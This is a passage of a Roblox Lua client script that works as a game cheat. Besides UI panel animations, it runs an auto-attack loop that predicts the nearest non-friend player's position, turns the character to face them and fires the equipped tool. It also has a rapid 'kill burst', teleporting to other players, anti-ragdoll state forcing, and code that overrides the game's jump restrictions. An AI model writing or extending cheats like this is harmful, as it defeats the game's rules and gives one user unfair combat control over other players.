				TweenService:Create(l, panelTween, { BackgroundTransparency = 0.08, TextTransparency = 0 }):Play()
			else
				TweenService:Create(l, panelTween, { TextTransparency = 0 }):Play()
			end
		end
		for _, b in ipairs(buttons) do
			if b.Name == "TargetCheckBox" then
				local isOn = (b.BackgroundColor3 == Color3.fromRGB(52, 199, 89))
				TweenService:Create(b, panelTween, { BackgroundTransparency = isOn and 0.12 or 0.35, TextTransparency = 1 }):Play()
			elseif b.Name == "RowDoubleClickArea" then
				TweenService:Create(b, panelTween, { BackgroundTransparency = 1, TextTransparency = 1 }):Play()
			else
				TweenService:Create(b, panelTween, { BackgroundTransparency = 0, TextTransparency = 0 }):Play()
			end
		end
		for _, s in ipairs(strokes) do
			TweenService:Create(s, panelTween, { Transparency = 0.22 }):Play()
		end
	else
		if not tpPanel.Visible then
			if not menuPanel.Visible then menuDismissBackdrop.Visible = false end
			return
		end
		if not menuPanel.Visible then menuDismissBackdrop.Visible = false end
		local frames, labels, buttons, strokes = collectTpTargets()
		local outTween = TweenService:Create(tpPanel, panelTween, { BackgroundTransparency = 1 })
		outTween:Play()
		TweenService:Create(tpStroke, panelTween, { Transparency = 1 }):Play()
		for _, f in ipairs(frames) do TweenService:Create(f, panelTween, { BackgroundTransparency = 1 }):Play() end
		for _, l in ipairs(labels) do
			if l == tpSearchBox then
				TweenService:Create(l, panelTween, { BackgroundTransparency = 1, TextTransparency = 1 }):Play()
			else
				TweenService:Create(l, panelTween, { TextTransparency = 1 }):Play()
			end
		end
		for _, b in ipairs(buttons) do TweenService:Create(b, panelTween, { BackgroundTransparency = 1, TextTransparency = 1 }):Play() end
		for _, s in ipairs(strokes) do TweenService:Create(s, panelTween, { Transparency = 1 }):Play() end
		outTween.Completed:Connect(function()
			if tpAnimSeq ~= seq or isDestroyed then return end
			tpPanel.Visible = false
			tpSearchBox.Visible = false
			if menuPanel.Visible then
				TweenService:Create(menuPanel, TweenInfo.new(0.24, Enum.EasingStyle.Quint, Enum.EasingDirection.Out), {
					Position = UDim2.fromScale(0.5, 0.5),
				}):Play()
			else
				syncMenuBtnAndClamp()
			end
		end)
	end
end

setTpPanelVisible = function(open)
	setTpPanelVisibleAnimated(open)
end

local function closeAllMenus()
	setMenuPanelVisibleAnimated(false)
	setTpPanelVisibleAnimated(false)
end

local lastTpToggleClock = 0
local function toggleTpPanelDebounced()
	local now = os.clock()
	if (now - lastTpToggleClock) < 0.12 then return end
	lastTpToggleClock = now
	setTpPanelVisibleAnimated(not tpPanel.Visible)
end

local lastMenuToggleClock = 0
local function toggleMainMenuDebounced()
	local now = os.clock()
	if (now - lastMenuToggleClock) < 0.12 then return end
	lastMenuToggleClock = now
	setMenuPanelVisibleAnimated(not menuPanel.Visible)
end

menuBtn.MouseButton1Click:Connect(toggleMainMenuDebounced)
menuBtn.Activated:Connect(toggleMainMenuDebounced)

tpMenuBtn.MouseButton1Click:Connect(toggleTpPanelDebounced)
tpMenuBtn.Activated:Connect(toggleTpPanelDebounced)

menuDismissBackdrop.MouseButton1Click:Connect(closeAllMenus)

do
	local function onOrientationOrViewportChanged()
		if isDestroyed then return end
		applyToggleRatioToViewport(false)
	end
	local cam = Workspace.CurrentCamera
	if cam then
		track(cam:GetPropertyChangedSignal("ViewportSize"):Connect(onOrientationOrViewportChanged))
	end
	track(Workspace:GetPropertyChangedSignal("CurrentCamera"):Connect(function()
		local newCam = Workspace.CurrentCamera
		if newCam then
			track(newCam:GetPropertyChangedSignal("ViewportSize"):Connect(onOrientationOrViewportChanged))
			onOrientationOrViewportChanged()
		end
	end))
	track(gui:GetPropertyChangedSignal("AbsoluteSize"):Connect(onOrientationOrViewportChanged))
end

getMyReferencePos = function()
	local myRoot = root or (player.Character and player.Character:FindFirstChild("HumanoidRootPart"))
	local myHum = hum or (player.Character and player.Character:FindFirstChildOfClass("Humanoid"))
	if myHum and myHum.SeatPart and myHum.SeatPart:IsA("BasePart") then
		return myHum.SeatPart.Position
	end
	if myRoot and myRoot:IsA("BasePart") and myRoot.Parent then
		return myRoot.Position
	end
	local myChar = char or player.Character
	local fallbackPart = myChar and (myChar:FindFirstChild("Head") or myChar:FindFirstChildWhichIsA("BasePart", true))
	if fallbackPart and fallbackPart:IsA("BasePart") then
		return fallbackPart.Position
	end
	local cam = Workspace.CurrentCamera
	return cam and cam.CFrame.Position or nil
end

getTargetPartForPlayer = function(tp)
	local tChar = tp and tp.Character
	if not tChar then return nil end
	return tChar:FindFirstChild("HumanoidRootPart")
		or tChar:FindFirstChild("UpperTorso")
		or tChar:FindFirstChild("Torso")
		or tChar:FindFirstChild("Head")
		or tChar:FindFirstChildWhichIsA("BasePart", true)
end

local function findToolByName(container, targetName)
	if not container or not targetName or targetName == "" then return nil end
	local exact = container:FindFirstChild(targetName)
	if exact and exact:IsA("Tool") then return exact end
	local lower = string.lower(targetName)
	for _, item in ipairs(container:GetChildren()) do
		if item:IsA("Tool") and string.lower(item.Name) == lower then
			return item
		end
	end
	return nil
end

local function findAttackTool()
	local equipped = char and char:FindFirstChildOfClass("Tool")
	if equipped then
		lastToolName = equipped.Name
		lockedTool = equipped
		return equipped
	end
	if lockedTool and lockedTool.Parent and lockedTool:IsA("Tool") then
		lastToolName = lockedTool.Name
		return lockedTool
	end
	local bp = player:FindFirstChild("Backpack") or backpack
	if lastToolName then
		local matched = findToolByName(char, lastToolName) or findToolByName(bp, lastToolName)
		if matched then
			lockedTool = matched
			return matched
		end
	end
	local fallback = bp and bp:FindFirstChildOfClass("Tool")
	if fallback then
		lockedTool = fallback
		lastToolName = fallback.Name
		return fallback
	end
	return nil
end

local function getPredictedTargetPos(oroot)
	local okPing, rtt = pcall(function()
		return player:GetNetworkPing()
	end)
	local pingSec = (okPing and type(rtt) == "number") and rtt or 0.06
	local leadTime = math.clamp(pingSec * 0.5 + 0.02, 0.02, 0.25)

	local vel = oroot.AssemblyLinearVelocity
	local flatVel = Vector3.new(vel.X, 0, vel.Z)
	if flatVel.Magnitude > 60 then
		flatVel = flatVel.Unit * 60
	end
	return oroot.Position + (flatVel * leadTime)
end

local function fireSingleAttack(activeTool, bypassGap)
	local now = os.clock()
	if not bypassGap and (now - lastAttackTick) < MIN_ATTACK_GAP then
		return false
	end
	local myPos = getMyReferencePos()
	if not myPos or not activeTool then return false end
	local closestPart, closestAimPos, best = nil, nil, BASE_DETECT_RANGE
	local useCustomTargets = hasAnyCustomBurstTarget()
	for _, op in ipairs(Players:GetPlayers()) do
		local isAllowedTarget = false
		if op ~= player and op.Character then
			if useCustomTargets then
				isAllowedTarget = isCustomBurstTarget(op)
			else
				local isFriend = false
				if not includeFriends then
					pcall(function() isFriend = player:IsFriendsWith(op.UserId) end)
				end
				isAllowedTarget = not isFriend
			end
		end
		if isAllowedTarget then
			local oroot = getTargetPartForPlayer(op)
			local ohum = op.Character:FindFirstChildOfClass("Humanoid")
			if oroot and (not ohum or ohum.Health > 0) then
				local predPos = getPredictedTargetPos(oroot)
				local dCur = (myPos - oroot.Position).Magnitude
				local dPred = (myPos - predPos).Magnitude
				local d = math.min(dCur, dPred)
				if d <= best then
					best = d
					closestPart = oroot
					closestAimPos = predPos
				end
			end
		end
	end
	if closestPart and hum and hum.Health > 0 then
		lastToolName = activeTool.Name
		lockedTool = activeTool
		pcall(function()
			local myRoot = root or (player.Character and player.Character:FindFirstChild("HumanoidRootPart"))
			if myRoot and myRoot:IsA("BasePart") then
				local aimPos = closestAimPos or closestPart.Position
				local lookTarget = Vector3.new(aimPos.X, myRoot.Position.Y, aimPos.Z)
				if (lookTarget - myRoot.Position).Magnitude > 1e-3 then
					myRoot.CFrame = CFrame.lookAt(myRoot.Position, lookTarget)
				end
			end
			swappingTool = true
			hum:UnequipTools()
			hum:EquipTool(activeTool)
			swappingTool = false
			activeTool:Activate()
			lastAttackTick = os.clock()
		end)
		return true
	end
	return false
end

local function ensureLoop()
	if isDestroyed or hbConn then return end
	fpsAccumulator = 0
	hbConn = RunService.Heartbeat:Connect(function(dt)
		if isDestroyed or not autoAttack or burstRunning then return end
		local activeTool = findAttackTool()
		if not activeTool then return end
		lockedTool = activeTool
		fireSingleAttack(activeTool, true)
	end)
end

local function stopLoop()
	if hbConn then
		pcall(function() hbConn:Disconnect() end)
		hbConn = nil
	end
end

local function setAutoAtk(on)
	if on then
		char = player.Character or char
		if char then
			hum = char:FindFirstChildOfClass("Humanoid") or hum
			root = char:FindFirstChild("HumanoidRootPart") or root
		end
		local t = findAttackTool()
		if t then
			lockedTool = t
			lastToolName = t.Name
		end
		autoAttack = true
		ensureLoop()
	else
		autoAttack = false
		burstRunning = false
		stopLoop()
		swappingTool = false
	end
	refreshBtn()
end

local function triggerKillBurst()
	if isDestroyed or burstRunning then return end
	local t = findAttackTool()
	if not t then return end
	lockedTool = t
	lastToolName = t.Name
	burstRunning = true
	task.spawn(function()
		for i = 1, KILL_BURST_COUNT do
			if isDestroyed then break end
			local curTool = findAttackTool()
			if not curTool then break end
			lockedTool = curTool
			fireSingleAttack(curTool, true)
			if i < KILL_BURST_COUNT then
				RunService.Heartbeat:Wait()
			end
		end
		burstRunning = false
	end)
end

do
	local MOVE_HOLD_SEC = 0.45
	local DOUBLE_TAP_WINDOW = 0.35
	local dragging, startPos, startInput, activeInput = false, UDim2.new(), Vector3.zero, nil
	local moved = false
	local dragUnlocked = false
	local holdSeq, holdFired, tracking = 0, false, false
	local lastTapClock = 0
	local lastToggleClock = 0

	local function toggleBurstOnce()
		local now = os.clock()
		if (now - lastToggleClock) < 0.14 then return end
		lastToggleClock = now
		setAutoAtk(not autoAttack)
	end

	track(burstBtn.InputBegan:Connect(function(inp)
		if isDestroyed or not gui.Enabled then return end
		if inp.UserInputType == Enum.UserInputType.MouseButton1 or inp.UserInputType == Enum.UserInputType.Touch then
			tracking = true
			moved = false
			dragUnlocked = false
			holdFired = false
			activeInput = inp
			local vpW, vpH = getViewportBounds()
			startPos = UDim2.fromOffset(
				burstBtn.Position.X.Scale * vpW + burstBtn.Position.X.Offset,
				burstBtn.Position.Y.Scale * vpH + burstBtn.Position.Y.Offset
			)
			startInput = inp.Position
			dragging = false
			holdSeq = holdSeq + 1
			local curHoldSeq = holdSeq

			task.delay(MOVE_HOLD_SEC, function()
				if not isDestroyed and tracking and holdSeq == curHoldSeq and not moved then
					dragUnlocked = true
					dragging = true
					TweenService:Create(burstBtn, TweenInfo.new(0.14, Enum.EasingStyle.Quad, Enum.EasingDirection.Out), {
						Size = UDim2.fromOffset(TOGGLE_DIAMETER + 6, TOGGLE_DIAMETER + 6),
					}):Play()
				end
			end)

			task.delay(KILL_HOLD_SEC + MOVE_HOLD_SEC, function()
				if not isDestroyed and tracking and holdSeq == curHoldSeq and not moved and not holdFired and autoAttack then
					holdFired = true
					triggerKillBurst()
				end
			end)
		end
	end))

	track(UserInputService.InputChanged:Connect(function(inp)
		if not tracking or not activeInput then return end
		if inp.UserInputType == Enum.UserInputType.MouseMovement or inp.UserInputType == Enum.UserInputType.Touch then
			local d = inp.Position - startInput
			if d.Magnitude > 6 then
				moved = true
			end
			if dragging and dragUnlocked then
				burstBtn.Position = UDim2.fromOffset(startPos.X.Offset + d.X, startPos.Y.Offset + d.Y)
				clampToggleToScreen()
			end
		end
	end))

	local function finishBurstInput(inp)
		if not tracking then return end
		if inp and inp.UserInputType ~= Enum.UserInputType.MouseButton1 and inp.UserInputType ~= Enum.UserInputType.Touch then
			return
		end
		local didMove = moved
		local didHold = holdFired
		local wasUnlocked = dragUnlocked
		tracking = false
		dragging = false
		dragUnlocked = false
		activeInput = nil
		holdSeq = holdSeq + 1
		TweenService:Create(burstBtn, TweenInfo.new(0.14, Enum.EasingStyle.Quad, Enum.EasingDirection.Out), {
			Size = UDim2.fromOffset(TOGGLE_DIAMETER, TOGGLE_DIAMETER),
		}):Play()
		clampToggleToScreen()
		if didMove or wasUnlocked then
			saveToggleRatio(savedToggleRatioX, savedToggleRatioY)
		end
		if didHold or wasUnlocked or didMove then return end

		local now = os.clock()
		if (now - lastTapClock) <= DOUBLE_TAP_WINDOW then
			lastTapClock = 0
			toggleBurstOnce()
		else
			lastTapClock = now
		end
	end

	track(burstBtn.InputEnded:Connect(finishBurstInput))
	track(UserInputService.InputEnded:Connect(finishBurstInput))
end

track(UserInputService.InputBegan:Connect(function(inp, gp)
	if isDestroyed or gp then return end
	if inp.KeyCode == Enum.KeyCode.R then
		setAutoAtk(not autoAttack)
	elseif inp.KeyCode == Enum.KeyCode.F then
		setTpPanelVisible(not tpPanel.Visible)
	end
end))

track(UserInputService.JumpRequest:Connect(function()
	if isDestroyed then return end
	local c = player.Character or char
	local h = c and c:FindFirstChildOfClass("Humanoid")
	local r = c and c:FindFirstChild("HumanoidRootPart")
	if c and h and r and h.Health > 0 and not isSeatedState(h, c, r) then
		ensureJumpReady(h)
		local now = os.clock()
		if (now - lastIceJumpTick) > 0.18 then
			lastIceJumpTick = now
			h:ChangeState(Enum.HumanoidStateType.Jumping)
			h.Jump = true
			local jumpVel = h.UseJumpPower and math.max(h.JumpPower, 50) or 50
			if r.AssemblyLinearVelocity.Y < jumpVel * 0.75 then
				r.AssemblyLinearVelocity = Vector3.new(r.AssemblyLinearVelocity.X, jumpVel, r.AssemblyLinearVelocity.Z)
			end
		end
	end
end))


local function teleportToPos(pos, targetChar, targetRoot)
	local c = targetChar or char or player.Character
	local r = targetRoot or (c and c:FindFirstChild("HumanoidRootPart"))
	if not c then return end
	local targetCF = CFrame.new(pos + Vector3.new(0, 2, 0))
	for attempt = 1, 8 do
		if isDestroyed then return end
		r = (r and r.Parent and r) or c:FindFirstChild("HumanoidRootPart")
		pcall(function()
			if r and r:IsA("BasePart") then
				r.AssemblyLinearVelocity = Vector3.zero
				r.AssemblyAngularVelocity = Vector3.zero
				r.CFrame = targetCF
			else
				c:PivotTo(targetCF)
			end
		end)
		task.wait(0.08)
		r = c:FindFirstChild("HumanoidRootPart")
		if r and (r.Position - targetCF.Position).Magnitude <= 6 then
			break
		end
	end
end

local spawnBindCount = 0

isFriendPlayer = function(op)
	if not op or op == player then return false end
	local ok, res = pcall(function() return player:IsFriendsWith(op.UserId) end)
	return ok and res == true
end

teleportCharacterToFriend = function(targetPlayer, targetChar, targetRoot)
	if not targetPlayer or not targetPlayer.Character then return false end
	local tRoot = getTargetPartForPlayer(targetPlayer)
	if not tRoot then return false end
	local c = targetChar or char or player.Character
	local r = targetRoot or (c and c:FindFirstChild("HumanoidRootPart"))
	if not c then return false end
	local destCF = CFrame.new(tRoot.Position + Vector3.new(0, 3, 0))
	for attempt = 1, 6 do
		if isDestroyed then return false end
		tRoot = getTargetPartForPlayer(targetPlayer) or tRoot
		destCF = CFrame.new(tRoot.Position + Vector3.new(0, 3, 0))
		r = (r and r.Parent and r) or c:FindFirstChild("HumanoidRootPart")
		pcall(function()
			if r and r:IsA("BasePart") then
				r.AssemblyLinearVelocity = Vector3.zero
				r.AssemblyAngularVelocity = Vector3.zero
				r.CFrame = destCF
			else
				c:PivotTo(destCF)
			end
		end)
		task.wait(0.05)
		r = c:FindFirstChild("HumanoidRootPart")
		if r and (r.Position - destCF.Position).Magnitude <= 8 then
			return true
		end
	end
	return true
end

local antiKbAnchorCF = nil
local antiKbAnchorTick = 0


local BASE_CAMERA_MAX_ZOOM = 100
local function applyBaseCameraZoomLimits()
	pcall(function()
		if player.CameraMaxZoomDistance < BASE_CAMERA_MAX_ZOOM then
			player.CameraMaxZoomDistance = BASE_CAMERA_MAX_ZOOM
		end
		if player.CameraMinZoomDistance > 0.5 then
			player.CameraMinZoomDistance = 0.5
		end
		local cam = Workspace.CurrentCamera
		if cam and cam.CameraType == Enum.CameraType.Custom then
			local h = (player.Character or char) and (player.Character or char):FindFirstChildOfClass("Humanoid")
			if h and cam.CameraSubject ~= h then
				cam.CameraSubject = h
			end
		end
	end)
end

local function bindChar(c)
	if isDestroyed then return end
	spawnBindCount += 1
	local isInitialBind = (spawnBindCount == 1) and (not _G["__BurstModeSawSecondSpawn"])
	if spawnBindCount >= 2 then
		_G["__BurstModeSawSecondSpawn"] = true
	end
	for _, x in ipairs(charConns) do pcall(function() x:Disconnect() end) end
	table.clear(charConns)
	lockedTool = nil
	burstRunning = false
	antiKbAnchorCF = nil
	antiKbAnchorTick = 0
	fovBetaState.LastCleanCamCFrame = nil
	fovBetaState.Tethering = false
	char = c
	hum = c:WaitForChild("Humanoid", 10)
	root = c:WaitForChild("HumanoidRootPart", 10)
	applyBaseCameraZoomLimits()
	if hum then
		table.insert(charConns, hum.StateChanged:Connect(function(_, newState)
			if isDestroyed or not hum or hum.Health <= 0 then return end
			if newState == Enum.HumanoidStateType.Ragdoll
				or newState == Enum.HumanoidStateType.FallingDown
				or newState == Enum.HumanoidStateType.PlatformStand
				or newState == Enum.HumanoidStateType.Physics then
				pcall(function()
					hum.PlatformStand = false
					hum:ChangeState(Enum.HumanoidStateType.Running)
				end)
			end
		end))
	end
	if pendingFriendTp and pendingFriendTp.attemptsLeft > 0 and os.clock() <= pendingFriendTp.expiresAt then
		local tpReq = pendingFriendTp
		tpReq.attemptsLeft = 0
		pendingFriendTp = nil
		task.spawn(function()
			if hum then
				local settle = os.clock() + 2
				while not isDestroyed and os.clock() < settle do
					if hum.Health > 0 and root and root.Parent then break end
					task.wait(0.05)
				end
			end
			local targetFriend = Players:GetPlayerByUserId(tpReq.userId)
			if not isDestroyed and targetFriend then
				for _ = 1, 4 do
					if not targetFriend.Parent then break end
					if teleportCharacterToFriend(targetFriend, c, root) then break end
					task.wait(0.25)
				end
			end
			tpBusy = false
		end)
	elseif (not isInitialBind) and extraToggleState then
		task.spawn(function()
			if hum then
				local settle = os.clock() + 2
				while not isDestroyed and os.clock() < settle do
					if hum.Health > 0 and root and root.Parent then break end
					task.wait(0.05)
				end
			end
			if not isDestroyed and extraToggleState then
				teleportToPos(FLOOR_SPAWN_POS, c, root)
			end
		end)
	end
	if autoAttack then ensureLoop() end
	if c then
		table.insert(charConns, c.ChildAdded:Connect(function(ch)
			if not isDestroyed and ch:IsA("Tool") and not swappingTool then
				lockedTool = ch
				lastToolName = ch.Name
			end
		end))
	end
end

local function isGlowTargetPlayer(op)
	if not op or op == player then return false end
	return string.lower(op.Name) == string.lower(SPECIAL_GLOW_USERNAME)
end

local function normalizeAvatarLight(tChar, created)
	for _, desc in ipairs(tChar:GetDescendants()) do
		if desc:IsA("BasePart") then
			if desc:GetAttribute("OrigLocalLight") == nil then
				desc:SetAttribute("OrigLocalLight", desc.LocalTransparencyModifier)
				desc:SetAttribute("OrigMaterial", desc.Material.Name)
				desc:SetAttribute("OrigReflectance", desc.Reflectance)
			end
			pcall(function()
				if desc.Material == Enum.Material.Neon then
					desc.Material = Enum.Material.SmoothPlastic
				end
				desc.Reflectance = math.min(desc.Reflectance, 0.05)
			end)
		elseif desc:IsA("PointLight") or desc:IsA("SpotLight") or desc:IsA("SurfaceLight") then
			if desc.Name ~= "GlowLight" then
				if desc:GetAttribute("OrigBrightness") == nil then
					desc:SetAttribute("OrigBrightness", desc.Brightness)
				end
				pcall(function()
					desc.Brightness = math.min(desc.Brightness, 1.5)
				end)
			end
		end
	end
end

local SOFT_OUTLINE_TRANSPARENCY = 0.97
local FULL_OUTLINE_TRANSPARENCY = 0.85

local function syncGlowRigMode(tChar, rig)
	if not rig then return end
	local targetOutlineTrans = glowBoostEnabled and FULL_OUTLINE_TRANSPARENCY or SOFT_OUTLINE_TRANSPARENCY
	for _, inst in ipairs(rig) do
		if inst and inst.Parent then
			pcall(function()
				if inst:IsA("Highlight") then
					inst.FillTransparency = 1
					inst.OutlineTransparency = targetOutlineTrans
				elseif inst:IsA("PointLight") then
					inst.Enabled = glowBoostEnabled
					inst.Brightness = 10
					inst.Range = 14
				end
			end)
		end
	end
	if not glowBoostEnabled then
		for i = #rig, 1, -1 do
			local inst = rig[i]
			if inst and inst:IsA("PointLight") then
				pcall(function() inst:Destroy() end)
				table.remove(rig, i)
			end
		end
	else
		local hasLight = false
		for _, inst in ipairs(rig) do
			if inst and inst:IsA("PointLight") then hasLight = true; break end
		end
		if not hasLight then
			local anchor = tChar:FindFirstChild("HumanoidRootPart")
				or tChar:FindFirstChild("UpperTorso")
				or tChar:FindFirstChild("Torso")
				or tChar:FindFirstChild("Head")
			if anchor and anchor:IsA("BasePart") then
				pcall(function()
					local light = Instance.new("PointLight")
					light.Name = "GlowLight"
					light.Color = Color3.fromRGB(255, 255, 255)
					light.Brightness = 10
					light.Range = 14
					light.Shadows = false
					light.Parent = anchor
					table.insert(rig, light)
				end)
			end
		end
	end
end

local function attachGlowToChar(tChar)
	if glowRigByChar[tChar] then
		syncGlowRigMode(tChar, glowRigByChar[tChar])
		return
	end
	local anchor = tChar:FindFirstChild("HumanoidRootPart")
		or tChar:FindFirstChild("UpperTorso")
		or tChar:FindFirstChild("Torso")
		or tChar:FindFirstChild("Head")
	if not anchor or not anchor:IsA("BasePart") then return end
	local created = {}
	pcall(function()
		normalizeAvatarLight(tChar, created)

		local hl = Instance.new("Highlight")
		hl.Name = "GlowHighlight"
		hl.Adornee = tChar
		hl.FillColor = Color3.fromRGB(255, 255, 255)
		hl.FillTransparency = 1
		hl.OutlineColor = Color3.fromRGB(255, 255, 255)
		hl.OutlineTransparency = glowBoostEnabled and FULL_OUTLINE_TRANSPARENCY or SOFT_OUTLINE_TRANSPARENCY
		hl.DepthMode = Enum.HighlightDepthMode.Occluded
		hl.Parent = tChar
		table.insert(created, hl)

		if glowBoostEnabled then
			local light = Instance.new("PointLight")
			light.Name = "GlowLight"
			light.Color = Color3.fromRGB(255, 255, 255)
			light.Brightness = 10
			light.Range = 14
			light.Shadows = false
			light.Parent = anchor
			table.insert(created, light)
		end
	end)
	glowRigByChar[tChar] = created
end

function updateGlowAndShadow()
	if isDestroyed then
		clearGlowRigs()
		clearNearDimHighlights()
		return
	end

	local activeGlowChars = {}
	local glowAnchors = {}

	for _, op in ipairs(Players:GetPlayers()) do
		local tChar = op.Character
		if tChar and tChar.Parent and isGlowTargetPlayer(op) then
			activeGlowChars[tChar] = true
			attachGlowToChar(tChar)
			syncGlowRigMode(tChar, glowRigByChar[tChar])
			pcall(function() normalizeAvatarLight(tChar, glowRigByChar[tChar] or {}) end)
			if glowBoostEnabled then
				local tRoot = getTargetPartForPlayer(op)
				if tRoot then
					table.insert(glowAnchors, { char = tChar, pos = tRoot.Position })
				end
			end
		end
	end

	for mdl, rig in pairs(glowRigByChar) do
		if not activeGlowChars[mdl] or not mdl.Parent then
			if rig then
				for _, inst in ipairs(rig) do
					pcall(function() if inst and inst.Parent then inst:Destroy() end end)
				end
			end
			glowRigByChar[mdl] = nil
		end
	end

	if not glowBoostEnabled then
		clearNearDimHighlights()
		return
	end

	local activeDimChars = {}
	for _, op in ipairs(Players:GetPlayers()) do
		local oChar = op.Character
		if op ~= player and oChar and oChar.Parent and not activeGlowChars[oChar] then
			local oRoot = getTargetPartForPlayer(op)
			if oRoot then
				local closestFactor = 0
				for _, g in ipairs(glowAnchors) do
					local dist = (oRoot.Position - g.pos).Magnitude
					if dist <= NEAR_DIM_RADIUS then
						local factor = math.clamp(1 - (dist / NEAR_DIM_RADIUS), 0, 1)
						if factor > closestFactor then closestFactor = factor end
					end
				end
				if closestFactor > 0 then
					activeDimChars[oChar] = true
					local hl = nearDimHighlights[oChar]
					if not hl or not hl.Parent then
						hl = Instance.new("Highlight")
						hl.Name = "NearShadowHighlight"
						hl.Adornee = oChar
						hl.DepthMode = Enum.HighlightDepthMode.Occluded
						hl.Parent = oChar
						nearDimHighlights[oChar] = hl
					end
					hl.FillColor = Color3.fromRGB(0, 0, 0)
					hl.OutlineColor = Color3.fromRGB(0, 0, 0)
					hl.FillTransparency = 0.88 - (closestFactor * 0.62)
					hl.OutlineTransparency = 0.92 - (closestFactor * 0.55)
				end
			end
		end
	end

	for mdl, hl in pairs(nearDimHighlights) do
		if not activeDimChars[mdl] or not mdl.Parent then
			pcall(function() hl:Destroy() end)
			nearDimHighlights[mdl] = nil
		end
	end
end

local RIDE_KEYWORDS = {
	"carpet", "magic", "mount", "vehicle", "board", "hover", "surf", "broom",
	"seat", "chair", "throne", "sled", "boat", "car", "bike", "plane", "ride",
	"양탄자", "매직", "탈것", "탑승", "보드", "서핑", "빗자루"
}

local cachedRideActive = false
local cachedRideTick = 0
local rideRayParams = RaycastParams.new()
rideRayParams.FilterType = Enum.RaycastFilterType.Exclude

local function refreshRideCache(h, c, r)
	local now = os.clock()
	if (now - cachedRideTick) < 0.35 then
		return cachedRideActive
	end
	cachedRideTick = now
	local active = false
	local charModel = c or (h and h.Parent)
	if charModel then
		for _, d in ipairs(charModel:GetChildren()) do
			if d:IsA("WeldConstraint") or d:IsA("Weld") or d:IsA("Motor6D") or d:IsA("RigidConstraint") then
				local other = (d.Part0 and not d.Part0:IsDescendantOf(charModel)) and d.Part0
					or ((d.Part1 and not d.Part1:IsDescendantOf(charModel)) and d.Part1 or nil)
				if other and other:IsA("BasePart") then
					local n = string.lower(other.Name)
					local pn = other.Parent and string.lower(other.Parent.Name) or ""
					for _, kw in ipairs(RIDE_KEYWORDS) do
						if string.find(n, kw, 1, true) or string.find(pn, kw, 1, true) then
							active = true
							break
						end
					end
					if active then break end
				end
			end
		end
	end
	if not active then
		local rootPart = r or (charModel and charModel:FindFirstChild("HumanoidRootPart"))
		if rootPart and rootPart:IsA("BasePart") then
			rideRayParams.FilterDescendantsInstances = charModel and { charModel } or {}
			local hit = Workspace:Raycast(rootPart.Position, Vector3.new(0, -6.5, 0), rideRayParams)
			if hit and hit.Instance then
				local p = hit.Instance
				local n = string.lower(p.Name)
				local pn = p.Parent and string.lower(p.Parent.Name) or ""
				for _, kw in ipairs(RIDE_KEYWORDS) do
					if string.find(n, kw, 1, true) or string.find(pn, kw, 1, true) then
						active = true
						break
					end
				end
			end
		end
	end
	cachedRideActive = active
	return active
end

local function isSeatedState(h, c, r)
	if not h then return false end
	if h.Sit or (h.SeatPart ~= nil) then return true end
	local ok, st = pcall(function() return h:GetState() end)
	if ok and st == Enum.HumanoidStateType.Seated then return true end
	local charModel = c or h.Parent
	if charModel then
		local tool = charModel:FindFirstChildOfClass("Tool")
		if tool then
			local tn = string.lower(tool.Name)
			for _, kw in ipairs(RIDE_KEYWORDS) do
				if string.find(tn, kw, 1, true) then
					return true
				end
			end
		end
		if ok and st == Enum.HumanoidStateType.Freefall and r and r.AssemblyLinearVelocity.Y > -95 then
			if tool then
				local tn = string.lower(tool.Name)
				if string.find(tn, "carpet", 1, true) or string.find(tn, "양탄자", 1, true) or string.find(tn, "magic", 1, true) then
					return true
				end
			end
		end
	end
	return refreshRideCache(h, c, r)
end

local function isOnIceSurface(c, h, r)
	if not c or not h or not r then return false end
	local floorMat = h.FloorMaterial
	if floorMat == Enum.Material.Ice or floorMat == Enum.Material.Glacier then
		return true
	end
	local ok, hit = pcall(function()
		local params = RaycastParams.new()
		params.FilterDescendantsInstances = { c }
		params.FilterType = Enum.RaycastFilterType.Exclude
		return Workspace:Raycast(r.Position, Vector3.new(0, -6.5, 0), params)
	end)
	if ok and hit and hit.Instance then
		local inst = hit.Instance
		if inst.Material == Enum.Material.Ice or inst.Material == Enum.Material.Glacier then
			return true
		end
		local n = string.lower(inst.Name)
		if string.find(n, "ice", 1, true) or string.find(n, "얼음", 1, true) or string.find(n, "빙판", 1, true) then
			return true
		end
	end
	for _, part in ipairs(c:GetDescendants()) do
		if part:IsA("BasePart") and part.CustomPhysicalProperties then
			if part.CustomPhysicalProperties.Friction < 0.5 then
				return true
			end
		end
	end
	return false
end

local function ensureJumpReady(h)
	if not h or h.Health <= 0 then return end
	pcall(function()
		h:SetStateEnabled(Enum.HumanoidStateType.Jumping, true)
		h:SetStateEnabled(Enum.HumanoidStateType.Freefall, true)
		h:SetStateEnabled(Enum.HumanoidStateType.Running, true)
		h:SetStateEnabled(Enum.HumanoidStateType.Landed, true)
		if h.UseJumpPower then
			if h.JumpPower < 50 then h.JumpPower = 50 end
		else
			if h.JumpHeight < 7.2 then h.JumpHeight = 7.2 end
		end
	end)
end

local function applyIceSlidingAndJumpGuard(c, h, r)
	if not c or not h or not r or not r:IsA("BasePart") then return end
	if isSeatedState(h, c, r) then return end

	ensureJumpReady(h)
	pcall(function()
		local moveDir = h.MoveDirection
		local v = r.AssemblyLinearVelocity
		r.AssemblyAngularVelocity = Vector3.zero

		local onIce = isOnIceSurface(c, h, r)
		if onIce then
			if moveDir.Magnitude > 0.05 then
				local spd = math.max(h.WalkSpeed, 16)
				local tv = moveDir.Unit * spd
				r.AssemblyLinearVelocity = Vector3.new(tv.X, v.Y, tv.Z)
			else
				r.AssemblyLinearVelocity = Vector3.new(0, v.Y, 0)
			end
			for _, part in ipairs(c:GetDescendants()) do
				if part:IsA("BasePart") then
					part.CustomPhysicalProperties = PhysicalProperties.new(0.7, 2.0, 0.0, 2.0, 1.0)
				end
			end
		end

		-- Override jump lock even if the game sets JumpPower=0, JumpHeight=0, or disables Jumping state
		local wantsJump = false
		pcall(function()
			wantsJump = h.Jump or UserInputService:IsKeyDown(Enum.KeyCode.Space)
		end)
		if wantsJump then
			local now = os.clock()
			if (now - lastIceJumpTick) > 0.16 then
				local st = h:GetState()
				if st == Enum.HumanoidStateType.Running
					or st == Enum.HumanoidStateType.Landed
					or st == Enum.HumanoidStateType.GettingUp
					or math.abs(v.Y) < 3.0 then
					lastIceJumpTick = now
					h:SetStateEnabled(Enum.HumanoidStateType.Jumping, true)
					h:ChangeState(Enum.HumanoidStateType.Jumping)
					h.Jump = true
					local jumpVel = h.UseJumpPower and math.max(h.JumpPower, 50) or 50
